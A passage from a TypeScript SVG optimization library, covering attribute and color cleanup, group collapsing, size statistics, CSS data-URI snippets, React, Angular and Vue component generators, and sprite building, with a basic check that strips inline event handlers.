          vendorAttrsRemoved++;
          continue;
        }

        // Default attribute removal
        if (removeDefaultAttrs && lowerTag !== 'svg') {
          const defaults = DEFAULT_ATTR_VALUES[lowerAttr];
          if (defaults && defaults.includes(attr.value.trim())) {
            stats.defaultAttrsRemoved++;
            continue;
          }
        }

        let name = attr.name;
        if (cleanupIdsAndDefs && lowerAttr === 'xlink:href') {
          name = 'href';
        }

        let val = attr.value;
        // Color handling (map / currentColor / shorten)
        if (COLOR_ATTRS.has(lowerAttr) && val.trim() && val.trim() !== 'none' && !val.trim().startsWith('url(')) {
          const currentNorm = normalizeHexColor(val, true).color;
          if (colorMap[currentNorm]) {
            val = colorMap[currentNorm];
          } else if (colorMap[val.trim()]) {
            val = colorMap[val.trim()];
          } else if (convertToCurrentColor && val.trim() !== 'currentColor') {
            val = 'currentColor';
          } else {
            const c = normalizeHexColor(val, shortenColors);
            if (c.changed) stats.colorsShortened++;
            val = c.color;
          }
        } else if (lowerAttr === 'style') {
          val = val.trim().replace(/\s*;\s*$/, '');
          val = val.replace(/(fill|stroke|stop-color)\s*:\s*([^;]+)/gi, (_, prop: string, cVal: string) => {
            const trimC = cVal.trim();
            if (trimC === 'none' || trimC.startsWith('url(')) return `${prop}:${trimC}`;
            const normC = normalizeHexColor(trimC, true).color;
            if (colorMap[normC]) return `${prop}:${colorMap[normC]}`;
            if (convertToCurrentColor) return `${prop}:currentColor`;
            const c = normalizeHexColor(trimC, shortenColors);
            if (c.changed) stats.colorsShortened++;
            return `${prop}:${c.color}`;
          });
        } else if (['x', 'y', 'x1', 'y1', 'x2', 'y2', 'cx', 'cy', 'r', 'rx', 'ry', 'width', 'height', 'stroke-width', 'viewBox', 'points', 'transform'].includes(attr.name)) {
          val = numericAttrRound(val, removeDefaultAttrs && attr.name !== 'viewBox');
        }

        nextAttrs.push({ name, value: val });
      }
      node.attrs = nextAttrs;

      // Recurse children
      node.children = transformNodes(node.children, insideDefs || lowerTag === 'defs');

      // Convert basic shapes to <path>
      if (convertShapesToPath && ['rect', 'line', 'polygon', 'polyline', 'circle'].includes(lowerTag)) {
        if (tryConvertShapeToPath(node, precision)) {
          stats.shapesConverted++;
        }
      }

      // Compact path `d`
      if (node.tag === 'path') {
        const dAttr = node.attrs.find(a => a.name === 'd');
        if (dAttr) {
          const beforeD = dAttr.value;
          const res = compactPathData(dAttr.value, precision, compactPaths);
          dAttr.value = res.d;
          stats.pathCommands += res.commandCount;
          if (res.d !== beforeD) pathsCompacted++;
        }
      }

      // Remove empty containers (<g>, <defs>, <symbol>, etc.)
      if (removeEmptyContainers && CONTAINER_TAGS.has(lowerTag) && node.children.length === 0) {
        stats.groupsCollapsed++;
        continue;
      }

      // Flatten redundant <g> wrappers with no id/class/style/transform/filter/clip-path/mask/opacity
      if (
        collapseGroups &&
        lowerTag === 'g' &&
        node.attrs.every(a => a.name === 'data-collapsed-safe' || (a.name === 'id' && !cleanupIdsAndDefs))
      ) {
        stats.groupsCollapsed++;
        out.push(...node.children);
        continue;
      }
      if (
        collapseGroups &&
        lowerTag === 'g' &&
        node.attrs.length === 0
      ) {
        stats.groupsCollapsed++;
        out.push(...node.children);
        continue;
      }
      // Single-child <g> merging when child has no conflicting attrs and g has no id/transform/clip-path/mask/filter
      if (
        collapseGroups &&
        lowerTag === 'g' &&
        node.children.length === 1 &&
        node.children[0].type === 'element' &&
        node.attrs.every(a => !['id', 'transform', 'clip-path', 'mask', 'filter', 'class', 'style'].includes(a.name))
      ) {
        const child = node.children[0];
        for (const ga of node.attrs) {
          if (!child.attrs.some(ca => ca.name === ga.name)) {
            child.attrs.push(ga);
          }
        }
        stats.groupsCollapsed++;
        out.push(child);
        continue;
      }

      out.push(node);
    }
    return out;
  };

  // Transform children of <svg> as well as <svg> itself
  svgRoot.children = transformNodes(svgRoot.children);

  // Also clean <svg> root attributes
  const rawW = svgRoot.attrs.find(a => a.name === 'width')?.value ?? '';
  const rawH = svgRoot.attrs.find(a => a.name === 'height')?.value ?? '';
  let rootViewBox = parseViewBox(svgRoot.attrs.find(a => a.name === 'viewBox')?.value);

  svgRoot.attrs = svgRoot.attrs
    .map(a => {
      if (a.name === 'viewBox') return { name: a.name, value: numericAttrRound(a.value, false) };
      if ((a.name === 'width' || a.name === 'height') && removeDefaultAttrs) {
        return { name: a.name, value: numericAttrRound(a.value, true) };
      }
      if (a.name === 'version' && removeDefaultAttrs) return null;
      if (stripMetadata && (a.name.startsWith('xmlns:inkscape') || a.name.startsWith('xmlns:sodipodi') || a.name.startsWith('xmlns:sketch') || a.name.startsWith('xmlns:i') || a.name === 'data-name')) {
        vendorAttrsRemoved++;
        return null;
      }
      if (/^on[a-z]+$/i.test(a.name)) {
        stats.securityIssuesFixed++;
        if (sanitizeXss) return null;
        warnings.push({ level: 'security', message: `Unsafe ${a.name} handler on root <svg>.` });
      }
      return a;
    })
    .filter((a): a is { name: string; value: string } => a !== null);

  // Derive viewBox if missing and responsiveViewBox requested
  if (responsiveViewBox) {
    if (!rootViewBox) {
      const wNum = Number(rawW.replace(/px$/i, ''));
      const hNum = Number(rawH.replace(/px$/i, ''));
      if (Number.isFinite(wNum) && Number.isFinite(hNum) && wNum > 0 && hNum > 0) {
        const vbStr = `0 0 ${roundNum(wNum, precision)} ${roundNum(hNum, precision)}`;
        svgRoot.attrs.push({ name: 'viewBox', value: vbStr });
        rootViewBox = { x: 0, y: 0, width: wNum, height: hNum };
      }
    }
    svgRoot.attrs = svgRoot.attrs.filter(a => a.name !== 'width' && a.name !== 'height');
  }

  // Cleanup unused <defs> children and unused xmlns:xlink
  if (cleanupIdsAndDefs) {
    const refs = collectReferencedIds(svgRoot.children);
    const filterDefs = (nodes: XmlNode[]): XmlNode[] =>
      nodes
        .map(n => {
          if (n.type !== 'element') return n;
          if (n.tag.toLowerCase() === 'defs') {
            n.children = n.children.filter(c => {
              if (c.type !== 'element') return true;
              const idAttr = c.attrs.find(a => a.name === 'id');
              if (idAttr && !refs.has(idAttr.value)) {
                stats.defsRemoved++;
                return false;
              }
              return true;
            });
            if (removeEmptyContainers && n.children.length === 0) return null;
          } else {
            // Strip unused id attributes on regular shapes
            n.attrs = n.attrs.filter(a => !(a.name === 'id' && !refs.has(a.value)));
            n.children = filterDefs(n.children);
          }
          return n;
        })
        .filter((n): n is XmlNode => n !== null);
    svgRoot.children = filterDefs(svgRoot.children);

    // Strip xmlns:xlink if no xlink: usage remains
    const hasXlinkAttr = JSON.stringify(svgRoot).includes('xlink:');
    if (!hasXlinkAttr) {
      const before = svgRoot.attrs.length;
      svgRoot.attrs = svgRoot.attrs.filter(a => a.name !== 'xmlns:xlink');
      if (svgRoot.attrs.length < before) vendorAttrsRemoved++;
    }
  }

  // Extract colors + count final AST metrics
  const colorCounts = new Map<string, { raw: string; count: number; sources: Set<string> }>();
  const walkStats = (list: XmlNode[], depth: number) => {
    if (depth > stats.maxDepth) stats.maxDepth = depth;
    for (const n of list) {
      if (n.type !== 'element') continue;
      stats.elementsAfter++;
      if (n.tag === 'path') stats.pathCount++;
      if (n.tag.toLowerCase() === 'image') {
        warnings.push({ level: 'info', message: 'Contains embedded raster <image>; vector optimization cannot shrink raster pixels.' });
      }
      for (const a of n.attrs) {
        const lname = a.name.toLowerCase();
        if (COLOR_ATTRS.has(lname)) {
          const val = a.value.trim();
          if (val && val !== 'none' && !val.startsWith('url(')) {
            const norm = normalizeHexColor(val, true).color;
            const entry = colorCounts.get(norm) ?? { raw: val, count: 0, sources: new Set<string>() };
            entry.count++;
            entry.sources.add(lname);
            colorCounts.set(norm, entry);
          }
        } else if (lname === 'style') {
          for (const m of a.value.matchAll(/(fill|stroke|stop-color)\s*:\s*([^;]+)/gi)) {
            const val = m[2].trim();
            if (val && val !== 'none' && !val.startsWith('url(')) {
              const norm = normalizeHexColor(val, true).color;
              const entry = colorCounts.get(norm) ?? { raw: val, count: 0, sources: new Set<string>() };
              entry.count++;
              entry.sources.add(m[1].toLowerCase());
              colorCounts.set(norm, entry);
            }
          }
        }
      }
      walkStats(n.children, depth + 1);
    }
  };
  walkStats([svgRoot], 1);

  const colors: SvgColorToken[] = Array.from(colorCounts.entries()).map(([normalized, info]) => ({
    color: info.raw,
    normalized,
    count: info.count,
    sources: Array.from(info.sources),
  }));

  // Refresh viewBox info & width/height
  rootViewBox = parseViewBox(svgRoot.attrs.find(a => a.name === 'viewBox')?.value);
  const finalW = svgRoot.attrs.find(a => a.name === 'width')?.value ?? '';
  const finalH = svgRoot.attrs.find(a => a.name === 'height')?.value ?? '';
  if (!rootViewBox) {
    warnings.push({ level: 'warn', message: 'Missing viewBox attribute — CSS resizing may clip instead of scaling.' });
  }
  const hasA11y =
    svgRoot.attrs.some(a => a.name === 'aria-label' || a.name === 'aria-hidden' || a.name === 'role') ||
    svgRoot.children.some(c => c.type === 'element' && c.tag.toLowerCase() === 'title');
  if (!hasA11y) {
    warnings.push({ level: 'info', message: 'No <title> or aria-hidden/aria-label — add aria-hidden="true" for decorative icons.' });
  }
  if (stats.securityIssuesFixed > 0 && sanitizeXss) {
    warnings.push({ level: 'security', message: `Stripped ${stats.securityIssuesFixed} unsafe script/event vector(s).` });
  }

  let optimized = serializeNodes([svgRoot], prettify, 0);
  if (!stripXmlDeclaration && parsed.hadXmlDecl) {
    optimized = `<?xml version="1.0" encoding="UTF-8"?>${prettify ? '\n' : ''}${optimized}`;
  }

  const afterBytes = new TextEncoder().encode(optimized).length;
  const gzipEstimatedBytes = estimateGzipSize(optimized);
  const savedPercent = beforeBytes > 0 ? Number((((beforeBytes - afterBytes) / beforeBytes) * 100).toFixed(1)) : 0;
  const dataUri = `data:image/svg+xml;utf8,${encodeURIComponent(optimized)}`;
  const base64 = encodeBase64Utf8(optimized);
  const base64DataUri = base64 ? `data:image/svg+xml;base64,${base64}` : '';

  const breakdown: SvgPassReport[] = [
    { id: 'comments', label: 'Comments & XML', detail: `${commentsRemoved} comment(s) stripped`, count: commentsRemoved + (parsed.hadXmlDecl || parsed.hadDoctype ? 1 : 0) },
    { id: 'metadata', label: 'Metadata & Vendor', detail: `${metadataRemoved} tags, ${vendorAttrsRemoved} attrs`, count: metadataRemoved + vendorAttrsRemoved },
    { id: 'defs', label: 'Unused Defs & Hidden', detail: `${stats.defsRemoved} defs, ${stats.hiddenRemoved} hidden`, count: stats.defsRemoved + stats.hiddenRemoved },
    { id: 'groups', label: 'Groups Collapsed', detail: `${stats.groupsCollapsed} wrappers flattened`, count: stats.groupsCollapsed },
    { id: 'attrs', label: 'Defaults & Colors', detail: `${stats.defaultAttrsRemoved} defaults, ${stats.colorsShortened} colors`, count: stats.defaultAttrsRemoved + stats.colorsShortened },
    { id: 'paths', label: 'Path Compaction', detail: `${pathsCompacted} paths · precision ${precision}`, count: pathsCompacted + stats.shapesConverted },
  ];

  return {
    optimized,
    beforeBytes,
    afterBytes,
    gzipEstimatedBytes,
    savedPercent,
    dataUri,
    base64DataUri,
    viewBox: rootViewBox,
    widthAttr: finalW,
    heightAttr: finalH,
    stats,
    breakdown,
    colors,
    warnings,
  };
}

export function buildSvgCssSnippets(res: SvgOptimizeResult): {
  utf8Url: string;
  base64Url: string;
  smallerVariant: 'utf8' | 'base64';
  cssBackground: string;
  cssMask: string;
} {
  const compactUri = `data:image/svg+xml,${res.optimized
    .replace(/"/g, "'")
    .replace(/%/g, '%25')
    .replace(/#/g, '%23')
    .replace(/</g, '%3C')
    .replace(/>/g, '%3E')
    .replace(/&/g, '%26')}`;
  const b64 = res.base64DataUri || res.dataUri;
  const smallerVariant = compactUri.length <= b64.length ? 'utf8' : 'base64';
  const best = smallerVariant === 'utf8' ? compactUri : b64;
  return {
    utf8Url: compactUri,
    base64Url: b64,
    smallerVariant,
    cssBackground: `.icon-svg {\n  width: 24px;\n  height: 24px;\n  background-image: url("${best}");\n  background-size: contain;\n  background-repeat: no-repeat;\n}`,
    cssMask: `.icon-mask {\n  width: 24px;\n  height: 24px;\n  background-color: currentColor;\n  mask: url("${best}") no-repeat center / contain;\n  -webkit-mask: url("${best}") no-repeat center / contain;\n}`,
  };
}

export function svgToReactTsx(optimizedSvg: string, componentName = 'SvgIcon'): string {
  const parsed = parseSvgXmlAst(optimizedSvg);
  const svg = parsed.nodes.find((n): n is Extract<XmlNode, { type: 'element' }> => n.type === 'element' && n.tag.toLowerCase() === 'svg');
  if (!svg) return '';

  const convertAttrs = (attrs: { name: string; value: string }[], isRoot: boolean): { name: string; value: string }[] => {
    const out: { name: string; value: string }[] = [];
    for (const a of attrs) {
      if (isRoot && (a.name === 'xmlns' || a.name === 'xmlns:xlink')) continue;
      if (a.name === 'style') continue; // omit raw CSS string in JSX sample cleanly
      const mapped =
        SVG_ATTR_TO_REACT[a.name] ??
        a.name.replace(/-([a-z])/g, (_, ch: string) => ch.toUpperCase());
      out.push({ name: mapped, value: a.value });
    }
    return out;
  };

  const renderJsx = (nodes: XmlNode[], depth: number, isRoot = false): string => {
    const indent = '  '.repeat(depth);
    return nodes
      .map(n => {
        if (n.type === 'text') return `${indent}${n.value.trim()}`;
        if (n.type === 'comment' || n.type === 'cdata') return '';
        const attrs = convertAttrs(n.attrs, isRoot)
          .map(a => `${a.name}="${escapeAttrValue(a.value)}"`)
          .join(' ');
        const spread = isRoot ? ' {...props}' : '';
        const attrPart = attrs ? ` ${attrs}` : '';
        if (n.children.length === 0) {
          return `${indent}<${n.tag}${attrPart}${spread} />`;
        }
        const inner = renderJsx(n.children, depth + 1, false);
        return `${indent}<${n.tag}${attrPart}${spread}>\n${inner}\n${indent}</${n.tag}>`;
      })
      .filter(Boolean)
      .join('\n');
  };

  const jsxBody = renderJsx([svg], 2, true);
  return `import type { SVGProps } from 'react';\n\nexport function ${componentName}(props: SVGProps<SVGSVGElement>) {\n  return (\n${jsxBody}\n  );\n}\n`;
}

export function svgToAngularComponent(optimizedSvg: string, selector = 'app-svg-icon', className = 'SvgIconComponent'): string {
  const indented = optimizedSvg
    .split('\n')
    .map(l => `    ${l}`)
    .join('\n');
  return `import { ChangeDetectionStrategy, Component } from '@angular/core';\n\n@Component({\n  selector: '${selector}',\n  standalone: true,\n  changeDetection: ChangeDetectionStrategy.OnPush,\n  template: \`\n${indented}\n  \`,\n})\nexport class ${className} {}\n`;
}

export function svgToVueSfc(optimizedSvg: string): string {
  return `<template>\n  ${optimizedSvg}\n</template>\n\n<script setup lang="ts">\n// Inherited attributes bind directly to root <svg> in Vue 3.\n</script>\n`;
}

export function buildSvgSprite(items: SvgSpriteItemInput[], opts: SvgOptimizeOptions = {}): SvgSpriteResult {
  const usedIds = new Set<string>();
  const symbols: string[] = [];
  const usages: string[] = [];
  const results: SvgSpriteItemResult[] = [];
  let totalBeforeBytes = 0;
  let totalAfterBytes = 0;

  for (const item of items) {
    const cleanBase = (item.id || item.name || 'icon')
      .replace(/\.svg$/i, '')
      .trim()
      .toLowerCase()
      .replace(/[^a-z0-9_-]+/g, '-')
      .replace(/^-+|-+$/g, '') || 'icon';
    let uniqueId = cleanBase;
    let suffix = 2;
    while (usedIds.has(uniqueId)) {
      uniqueId = `${cleanBase}-${suffix++}`;
    }
    usedIds.add(uniqueId);

    try {
      const opt = optimizeSvg(item.rawSvg, { ...opts, prettify: false });
      const parsed = parseSvgXmlAst(opt.optimized);
      const svg = parsed.nodes.find((n): n is Extract<XmlNode, { type: 'element' }> => n.type === 'element' && n.tag.toLowerCase() === 'svg');
      const vb =
        svg?.attrs.find(a => a.name === 'viewBox')?.value ??
        (opt.viewBox ? `${opt.viewBox.x} ${opt.viewBox.y} ${opt.viewBox.width} ${opt.viewBox.height}` : '0 0 24 24');
      const inner = svg ? serializeNodes(svg.children, false, 0) : '';
      symbols.push(`  <symbol id="${uniqueId}" viewBox="${vb}">${inner}</symbol>`);
      usages.push(`<svg width="24" height="24" aria-hidden="true"><use href="#${uniqueId}" /></svg>`);
      totalBeforeBytes += opt.beforeBytes;
      totalAfterBytes += opt.afterBytes;
      results.push({
        id: uniqueId,
        name: item.name,
        beforeBytes: opt.beforeBytes,
        afterBytes: opt.afterBytes,
        savedPercent: opt.savedPercent,
        viewBox: vb,
        dataUri: opt.dataUri,
        optimizedSvg: opt.optimized,
      });
    } catch (e: unknown) {
      results.push({
        id: uniqueId,
        name: item.name,
        beforeBytes: new TextEncoder().encode(item.rawSvg).length,
        afterBytes: 0,
        savedPercent: 0,
        viewBox: '',
        dataUri: '',
        optimizedSvg: '',
        error: e instanceof Error ? e.message : 'Invalid SVG',
      });
    }
  }

  const spriteSvg = `<svg xmlns="http://www.w3.org/2000/svg" style="display:none">\n${symbols.join('\n')}\n</svg>`;
  return {
    spriteSvg,
    usageSnippet: usages.join('\n'),
    totalBeforeBytes,
    totalAfterBytes,
    spriteBytes: new TextEncoder().encode(spriteSvg).length,
    items: results,
  };
}
